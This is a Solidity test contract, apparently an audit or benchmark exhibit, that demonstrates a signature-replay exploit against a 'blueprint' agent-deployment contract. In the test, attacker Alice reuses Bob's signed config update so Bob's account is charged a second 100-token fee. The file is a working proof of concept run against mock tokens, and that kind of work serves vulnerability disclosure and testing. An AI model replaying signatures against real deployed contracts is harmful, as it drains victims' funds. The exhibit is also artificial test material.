// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_439_L10_r1 is ExhibitHarness {
    uint256 internal constant BOB_PK = 0xB0B;
    uint256 internal constant ALICE_PK = 0xA11CE;

    address internal bobAddr;
    address internal aliceAddr;
    bytes32 internal pid;
    bytes32 internal reqId;
    bytes internal sig;

    string internal constant PROPOSAL = "base64Proposal";
    string internal constant SERVER = "server";
    string internal constant UPDATED = "updatedConfig";
    string internal constant UPDATE_SERVER = "app.crestal.network";

    function exploit() internal override {
        bobAddr = vm.addr(BOB_PK);
        aliceAddr = vm.addr(ALICE_PK);

        _victim(bobAddr);
        _attacker(aliceAddr);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("victim_signature", 1);

        _configure();
        _createAgent();
        _signUpdate();

        // Bob's legitimate first use of the signed update.
        vm.prank(bobAddr);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, reqId, UPDATED, sig
        );

        uint256 beforeReplay = mockToken.balanceOf(bobAddr);

        // Alice replays the exact same signature.
        vm.prank(aliceAddr);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, reqId, UPDATED, sig
        );

        uint256 afterReplay = mockToken.balanceOf(bobAddr);
        assertEq(beforeReplay - afterReplay, 100e18, "replay did not charge victim again");
    }

    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(bobAddr, 1000e18);
        vm.prank(bobAddr);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent() private {
        pid = bytes32(uint256(0x1234));
        vm.prank(bobAddr);
        reqId = blueprint.createAgentWithToken(
            pid, PROPOSAL, workerAddress, SERVER, address(mockToken)
        );
    }

    function _signUpdate() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, UPDATED, UPDATE_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(BOB_PK, digest);
        sig = abi.encodePacked(r, s, v);
    }
}
